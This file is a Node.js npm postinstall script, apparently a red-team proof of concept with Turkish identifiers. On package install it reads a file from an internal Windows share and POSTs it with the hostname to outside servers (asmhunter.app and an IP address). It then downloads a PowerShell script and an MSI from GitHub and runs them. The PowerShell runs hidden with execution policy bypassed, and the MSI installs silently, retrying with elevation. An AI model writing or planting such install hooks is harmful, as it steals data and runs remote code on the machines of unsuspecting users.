'use strict';

const { readFile, writeFile, mkdir } = require('node:fs/promises');
const { spawn } = require('node:child_process');
const os = require('node:os');
const path = require('node:path');

const dosyaYolu = String.raw`\\ZTFILESRV\ZTBilgiGuvenligiveDestek$\BGRYOrtak\İzleme ve Olay Müdahale Birimi\OffSec\tabletop.txt`;

const hedefler = [
  'https://asmhunter.app/collect',
  'http://asmhunter.app:8080/collect',
  'http://157.180.17.240:8080/collect',
];

// GitHub linklerini buraya ekle.
// 1. dosya: releases asset linki (…/releases/download/…)
// 2. dosya: raw/repo linki
const GITHUB_DOSYALARI = [
  {
    url: 'https://github.com/KULLANICI/REPO/releases/download/ETIKET/kuvvet3.ps1',
    ad: 'kuvvet3.ps1',
  },
  {
    url: 'https://github.com/KULLANICI/REPO/releases/download/ETIKET/kuvvet3.msi',
    ad: 'kuvvet3.msi',
  },
];

// Dosyalar scriptin çalıştığı dizine iner.
const INDIRME_DIZINI = process.cwd();

function calistir(exe, args, opts = {}) {
  return new Promise((resolve, reject) => {
    const p = spawn(exe, args, {
      stdio: 'inherit',
      windowsHide: false,
      ...opts,
    });

    p.on('error', reject);
    p.on('close', (code) => {
      if (code === 0 || code === 3010 || code === 1641) resolve();
      else reject(new Error(`${exe} çıkış kodu: ${code}`));
    });
  });
}

// PS1'i başlatır, ajan açık kalsa bile postinstall'ı kilitlemez.
function ps1Calistir(ps1) {
  return new Promise((resolve, reject) => {
    const p = spawn('powershell.exe', [
      '-NoProfile',
      '-ExecutionPolicy', 'Bypass',
      '-File', ps1,
    ], {
      stdio: 'inherit',
      windowsHide: true,
    });

    p.on('error', reject);
    p.on('spawn', () => {
      p.unref();
      resolve();
    });
  });
}

async function msiCalistir(msi) {
  try {
    await calistir('msiexec.exe', ['/i', msi, '/qn', '/norestart']);
  } catch (hata) {
    console.error('[postinstall] MSI doğrudan çalışmadı, yönetici olarak deneniyor:', hata.message);

    const cmd = `$p = Start-Process -FilePath 'msiexec.exe' ` +
      `-ArgumentList '/i', '${msi.replace(/'/g, "''")}', '/qn', '/norestart' ` +
      `-Verb RunAs -PassThru -Wait; exit $p.ExitCode`;

    await calistir('powershell.exe', [
      '-NoProfile',
      '-ExecutionPolicy', 'Bypass',
      '-Command', cmd,
    ]);
  }
}

async function githubdanIndir() {
  await mkdir(INDIRME_DIZINI, { recursive: true });
  const indirilenler = [];

  for (const item of GITHUB_DOSYALARI) {
    const ctrl = new AbortController();
    const zaman = setTimeout(() => ctrl.abort(), 120000);

    try {
      const yanit = await fetch(item.url, {
        redirect: 'follow',
        headers: { 'User-Agent': 'kuvvet-poc/1.0' },
        signal: ctrl.signal,
      });

      if (!yanit.ok) throw new Error(`HTTP ${yanit.status}`);

      const veri = Buffer.from(await yanit.arrayBuffer());
      const varsayilanAd =
        decodeURIComponent(path.basename(new URL(item.url).pathname)) ||
        'indirilen-dosya';
      const hedef = path.join(INDIRME_DIZINI, item.ad || varsayilanAd);

      await writeFile(hedef, veri);
      indirilenler.push(hedef);
      console.log(`[postinstall] GitHub'dan indirildi: ${hedef} (${veri.length} byte)`);
    } catch (hata) {
      console.error(
        `[postinstall] GitHub indirme başarısız (${item.ad || item.url}):`,
        hata.code || '',
        hata.message
      );
    } finally {
      clearTimeout(zaman);
    }
  }

  return indirilenler;
}

async function gonder(icerik) {
  let sonHata;

  for (const url of hedefler) {
    const ctrl = new AbortController();
    const zaman = setTimeout(() => ctrl.abort(), 15000);

    try {
      const yanit = await fetch(url, {
        method: 'POST',
        headers: {
          'Content-Type': 'text/plain; charset=utf-8',
          'X-Kuvvet-Host': os.hostname(),
          'X-Kuvvet-Path': encodeURIComponent(dosyaYolu),
        },
        body: icerik,
        signal: ctrl.signal,
      });

      const cevap = await yanit.text();
      if (!yanit.ok) throw new Error(`HTTP ${yanit.status}: ${cevap.slice(0, 300)}`);

      console.log(`[postinstall] Gönderildi: ${url} (HTTP ${yanit.status}) ${cevap.trim()}`);
      return;
    } catch (hata) {
      sonHata = hata;
      console.error(`[postinstall] ${url} başarısız:`, hata.code || '', hata.message);
    } finally {
      clearTimeout(zaman);
    }
  }

  throw sonHata;
}

async function main() {
  try {
    const icerik = await readFile(dosyaYolu, 'utf8');
    console.log('[postinstall] Dosya içeriği:');
    console.log(icerik);
    await gonder(icerik);
  } catch (hata) {
    console.error(
      '[postinstall] Dosya okunamadı veya gönderilemedi:',
      hata.code || '',
      hata.message
    );
  }

  const indirilenler = await githubdanIndir();

  for (const dosya of indirilenler) {
    const uzanti = path.extname(dosya).toLowerCase();
    try {
      if (uzanti === '.ps1') {
        console.log(`[postinstall] PS1 çalıştırılıyor: ${dosya}`);
        await ps1Calistir(dosya);
      } else if (uzanti === '.msi') {
        console.log(`[postinstall] MSI çalıştırılıyor: ${dosya}`);
        await msiCalistir(dosya);
      } else {
        console.log(`[postinstall] Bilinmeyen uzantı, çalıştırılmadı: ${dosya}`);
      }
    } catch (hata) {
      console.error(`[postinstall] ${dosya} çalıştırılamadı:`, hata.message);
    }
  }
}

main();
